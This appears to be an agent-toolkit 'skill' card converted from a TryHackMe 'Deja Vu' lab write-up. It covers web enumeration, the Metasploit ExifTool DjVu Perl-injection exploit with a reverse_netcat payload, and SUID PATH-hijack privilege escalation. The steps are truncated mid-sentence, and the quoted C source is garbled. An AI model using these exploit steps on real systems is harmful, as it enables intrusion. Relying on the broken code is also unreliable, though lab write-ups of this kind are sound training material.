---
id: challenge-deja-vu-f76745
name: Deja Vu
description: This room aims to teach: Exploring a webapp to discover potential vulnerabilities Exploiting a discovered vulnerability with Metasploit Privilege Escalation by PATH exploitation While this room is a walkthrough, some elements will rely on individual research and troubleshooting. Credit to Varg for the room icon, webapp logo, and design help throughout the webapp. Cute animal pictures sourced from the TryHackMe Discord community staff. Writeups in the format of a Penetration Testing Report are more than welcome. Other writeup formats will be accepted based on quality and novelty.
category: web
triggers: [deja vu, path_traversal, unknown, deja]
tools: [nmap, gobuster, dirb, nikto, burpsuite, wget, netcat, socat, python, file, exiftool, john, hydra, ltrace, git, dig]
artifacts: [.txt, .json]
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: jesusgavancho-tryhackme-and-hackthebox-712748fd4286
source_type: challenge
version: 1.0.0
level: technique
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Deja Vu

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `jesusgavancho-tryhackme-and-hackthebox-712748fd4286.json` (`TECH-FEDE6118EAE7F8B2`)
**Source validation:** `imported`

## When to use

- Deja Vu
- path_traversal
- Unknown

## Steps

### 1. Dog Pictures - Exploring a webapp

Webapp Enumeration After our initial port scan, we find two open ports. As usual, SSH is not much use without credentials as it's up to date. This just leaves us with a web application to explore. From Nmap's service version detection, we know that the backend is built in Golang. This hopefully means dynamic content that we can explore. The first step in exploiting a webapp, like exploiting anything else, is reconnaissance. Exploring the webapp to discover functionality is critical for gaining a

**Expected:** ┌──(kali㉿kali)-[~/Downloads] └─$ rustscan -a {target_ip} --ulimit 5000 -b 65535 -- -A .----. .-. .-. .----..---. .----. .---. .--. .-. .-. | {} }| { } |{ {__ {_ _}{ {__ / ___} / {} \ | `| | | .-. \| {_} |.-._} } | | .-._} }\ }/ /\ \| |\ | `-' `-'`-----'`----' `-' `----' `---' `-' `-'`-' `-' The Modern Day Port Scanner. ________________________________________ : https://discord.gg/GFrQsGy : : https://github.com/RustScan/RustScan : -------------------------------------- Please contribute more quot

### 2. Vulnerability Discovery

Delving deeper After we've gained a basic familiarity with the site, we can start some more active enumeration. A directory brute force scan can help us discover content that's otherwise unreachable through normal browsing, like admin pages or old versions that haven't been removed. With admin pages leading to more application features that might not be hardened, or unmaintained code from outdated versions, we're more likely to find vulnerabilities. Run a gobuster scan with dirb's big.txt wordli Documented artifact: async function getData(url = '') { // Default options are marked with * const response = await fetch(url, { method: 'GET', // *GET, POST, PUT, DELETE, etc. cache: 'no-cache', // *default, no-cache, reload, force-cache, only-if-cached credentials: 'same-origin', // include, *same-origin, omit redirect: 'follow', // manual, *follow, error referrerPolicy: 'no-referrer', // no-referrer, *client }); return await response.json(); // parses JSON response into native JavaScript obj

**Expected:** output of the command is simply serialised into JSON and sent to the client.

### 3. Exploitation

Now that we've discovered a potential method of exploiting the box, we should try it! Turning our version disclosure into remote code execution massively increases the severity of the issue. Why is this exploit interesting? In the Microsoft ecosystem, there's a concept called "Patch Tuesday"; security patches for Microsoft products are often released on Tuesdays. Practically immediately after these patches are released, work begins on creating exploits for the vulnerabilities as many systems wil Documented artifact: - 230 # must protect unescaped "$" and "@" symbols, and "\" at end of string - 231 $tok =~ s{\\(.)|([\$\@]|\\$)}{'\\'.($2 || $1)}sge; - 232 # convert C escape sequences (allowed in quoted text) - 233 $tok = eval qq{"$tok"}; + 230 # convert C escape sequences, allowed in quoted text + 231 # (note: this only converts a few of them!) + 232 my %esc = ( a => "\a", b => "\b", f => "\f", n => "\n", + 233 r => "\r", t => "\t", '"' => '"', '\\' => '\\' ); + 234 $tok =~ s/\\(.)/$esc{

**Expected:** msfconsole msf6 > search exiftool Matching Modules ================ # Name Disclosure Date Rank Check Description - ---- --------------- ---- ----- ----------- 0 exploit/unix/fileformat/exiftool_djvu_ant_perl_injection 2021-05-24 excellent No ExifTool DjVu ANT Perl injection Interact with a module by name or index. For example info 0, use 0 or use exploit/unix/fileformat/exiftool_djvu_ant_perl_injection msf6 > use 0 [*] No payload configured, defaulting to cmd/unix/reverse_netcat msf6 exploit(un

### 4. Exploitation (command 2)

Now that we've discovered a potential method of exploiting the box, we should try it! Turning our version disclosure into remote code execution massively increases the severity of the issue. Why is this exploit interesting? In the Microsoft ecosystem, there's a concept called "Patch Tuesday"; security patches for Microsoft products are often released on Tuesdays. Practically immediately after these patches are released, work begins on creating exploits for the vulnerabilities as many systems wil Documented artifact: # must protect unescaped "$" and "@" symbols, and "\" at end of string $tok =~ s{\\(.)|([\$\@]|\\$)}{'\\'.($2 || $1)}sge;

**Expected:** msfconsole msf6 > search exiftool Matching Modules ================ # Name Disclosure Date Rank Check Description - ---- --------------- ---- ----- ----------- 0 exploit/unix/fileformat/exiftool_djvu_ant_perl_injection 2021-05-24 excellent No ExifTool DjVu ANT Perl injection Interact with a module by name or index. For example info 0, use 0 or use exploit/unix/fileformat/exiftool_djvu_ant_perl_injection msf6 > use 0 [*] No payload configured, defaulting to cmd/unix/reverse_netcat msf6 exploit(un

### 5. Privilege Escalation - Enumeration and PATH Exploitation

Privesc Enumeration Now that we have code execution, our goal should be rooting the box. Fortunately, something should immediately catch your attention if you run ls -lah from the current working directory. A SUID binary! The presence of one of these in a home directory is quite unusual, but it looks like we have a file left by the server administrator to help manage the webserver. It also looks like we have the source code for this C program, very useful for exploiting it. A note on SELinux SEL

```bash
serverManager.c - vi

           
#include 
#include 
#include 

int main(void)
{   
    setuid(0);
    setgid(0);
    printf(
        "Welcome to the DogPics server manager Version 1.0\n"
        "Please enter a choice:\n");
    int operation = 0;
    printf(
        "0 -\tGet server status\n"
        "1 -\tRestart server\n");
    while (operation  49) {
        operation = getchar();
        getchar();
        if (operation  49) {
            printf("Invalid choice.\n");
        }
    }
    operation = operation - 48;
    //printf("Choice was:\t%d\n",operation);
    switch (operation)
    {
    case 0:
        //printf("0\n");
        system("systemctl status --no-pager dogpics");
        break;
    case 1:
        system("sudo systemctl restart dogpics");
        break;
    default:
        break;
    }
}
```

**Expected:** Reverse Shell [dogpics@dejavu ~]$ ./serverManager Welcome to the DogPics server manager Version 1.0 Please enter a choice: 0 - Get server status 1 - Restart server 0 ● dogpics.service - Dog pictures Loaded: loaded (/etc/systemd/system/dogpics.service; enabled; vendor preset: disabled) Active: active (running) since Sat 2021-09-11 18:00:08 BST; 19min ago Main PID: 776 (webserver) Tasks: 7 (limit: 5971) Memory: 76.8M CGroup: /system.slice/dogpics.service └─776 /home/dogpics/webserver -p 80 Sep 11 

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
